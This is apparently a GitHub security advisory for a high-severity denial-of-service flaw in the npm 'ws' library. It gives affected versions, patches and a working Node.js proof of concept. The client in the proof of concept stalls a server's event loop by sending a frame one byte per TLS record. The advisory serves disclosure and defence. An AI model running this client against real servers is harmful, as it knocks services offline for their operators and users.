---
id: "ghsa-25qv-j4h4-x525"
title: "GHSA-25qv-j4h4-x525: ws: DoS via event loop blocking when parsing WebSocket frames"
aliases:
  - "GHSA-25qv-j4h4-x525"
  - "CVE-2026-162251"
order: 79738768
ghsa:
  id: "GHSA-25qv-j4h4-x525"
  severity: "HIGH"
  published: "2026-12-31T00:19:33Z"
  modified: "2026-12-31T00:19:35Z"
  ecosystems:
    - "npm"
  packages:
    - "ws"
  cwes:
    - "CWE-400"
    - "CWE-407"
---

# GHSA-25qv-j4h4-x525: ws: DoS via event loop blocking when parsing WebSocket frames

| Field | Value |
| --- | --- |
| Advisory | GHSA-25qv-j4h4-x525 |
| Aliases | CVE-2026-162251 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` |
| Weaknesses | [CWE-400](https://cwe.mitre.org/data/definitions/400.html), [CWE-407](https://cwe.mitre.org/data/definitions/407.html) |
| Published | 2026-12-31T00:19:33Z |
| Modified | 2026-12-31T00:19:35Z |
| Reviewed by GitHub | 2026-12-31T00:19:33Z |
| Published by NVD | 2026-12-29T22:19:38Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| npm | ws | introduced 2.0.0, fixed 5.2.10 |  |
| npm | ws | introduced 6.0.0, fixed 6.2.9 |  |
| npm | ws | introduced 7.0.0, fixed 7.5.16 |  |
| npm | ws | introduced 8.0.0, fixed 8.23.4 |  |

## Details

##### Impact

The event loop of a receiving peer can be blocked for multiple seconds by another peer by exploiting quadratic time complexity when processing a large number of tiny buffered chunks. The attack is easier to carry out over TLS because TLS records are decrypted and surfaced individually as chunks to the application layer regardless of TCP coalescing, allowing a large volume of tiny chunks (such as single-byte chunks) to be delivered reliably, though it can also be triggered over plain TCP, where it is impractical. Stalling the event loop is a denial of service.

##### Proof of concept

The following example runs on `localhost`, but moving the server to a public cloud provider to reproduce real-world network conditions produces the same results.

```js
// server.mjs
import assert from 'node:assert';
import fs from 'node:fs';
import https from 'node:https';
import { WebSocketServer } from 'ws';

const wss = new WebSocketServer({ noServer: true });

const server = https.createServer({
  cert: fs.readFileSync('./cert.pem'),
  key: fs.readFileSync('./key.pem')
});

server.on('upgrade', function (request, socket, head) {
  let chunkCount = 0;
  let start;

  socket.on('data', function (chunk) {
    if (++chunkCount === 1) {
      assert.strictEqual(chunk.length, 14);
    } else {
      // Each 1-byte TLS record reaches the server as its own chunk and `'data'`
      // event regardless of how the TCP packets are merged.
      assert.strictEqual(chunk.length, 1);
    }

    if (chunkCount === 204801) {
      // The whole payload has been received. ws now removes the chunks from its
      // queue calling `Array.prototype.shift()` for each one of them.
      start = Date.now();
    }
  });

  wss.handleUpgrade(request, socket, head, function (ws) {
    ws.on('error', console.error);
    ws.on('message', function () {
      console.log('Event loop blocked for %d ms', Date.now() - start);
      // Prints: Event loop blocked for 44284 ms
    });
  });
});

server.listen(3000, function () {
  console.log('Server listening on port 3000');
});
```

```js
// client.mjs
import https from 'node:https';

const request = https.request({
  host: '127.0.0.1',
  headers: {
    Connection: 'Upgrade',
    Upgrade: 'websocket',
    'Sec-WebSocket-Key': 'dGhlIHNhbXBsZSBub25jZQ==',
    'Sec-WebSocket-Version': 13
  },
  port: 3000,
  rejectUnauthorized: false
});

request.on('upgrade', function (response, socket) {
  socket.resume();

  const n = 204800;
  const header = Buffer.alloc(14);

  // A masked binary frame (zero mask, payload len 127 64-bit).
  header[0] = 0x82;
  header[1] = 0xff;
  header.writeUInt32BE(n, 6);

  const buf = Buffer.from('a');
  let i = 0;

  function write() {
    if (i === n) {
      console.log('Whole frame sent in %d ms', Date.now() - start);
      // Prints: Whole frame sent in 1829 ms
      socket.end();
      return;
    }

    i++;

    // The payload goes out one byte per TLS record.
    socket.write(buf, write);
  }

  const start = Date.now();
  socket.write(header, write);
});

request.end();
```

##### Workarounds

In vulnerable versions, the issue can be mitigated by lowering the value of the `maxBufferedChunks` option, if available.

##### Patches

The vulnerability was fixed in ws@8.23.4 (https://github.com/websockets/ws/commit/568e954cc83a8b01c397a57b87d6c4a2944424b7) and backported to ws@7.5.16 (https://github.com/websockets/ws/commit/aab1a68ff0db10e3519cc18245b1d753dbb6d5ec), ws@6.2.9 (https://github.com/websockets/ws/commit/435090727c00c7895d06b27666b8f9d76fccf00b), and ws@5.2.10 (https://github.com/websockets/ws/commit/29a681e5368fee1dae6341e57fff306944e0bb78).

##### Credits

The vulnerability was responsibly disclosed by:

- [John Doe Antler](https://github.com/JohnDoeAntler)
- [zq9hlt0](https://github.com/zq9hlt0)
- [SounLabs](https://github.com/SounLabs)
- [Michal Brašna](https://github.com/Gobie)

## References

- WEB: <https://github.com/websockets/ws/security/advisories/GHSA-25qv-j4h4-x525>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-162251>
- WEB: <https://github.com/websockets/ws/commit/29a681e5368fee1dae6341e57fff306944e0bb78>
- WEB: <https://github.com/websockets/ws/commit/435090727c00c7895d06b27666b8f9d76fccf00b>
- WEB: <https://github.com/websockets/ws/commit/568e954cc83a8b01c397a57b87d6c4a2944424b7>
- WEB: <https://github.com/websockets/ws/commit/aab1a68ff0db10e3519cc18245b1d753dbb6d5ec>
- PACKAGE: <https://github.com/websockets/ws>
- WEB: <https://github.com/websockets/ws/releases/tag/5.2.10>
- WEB: <https://github.com/websockets/ws/releases/tag/6.2.9>
- WEB: <https://github.com/websockets/ws/releases/tag/7.5.16>
- WEB: <https://github.com/websockets/ws/releases/tag/8.23.4>
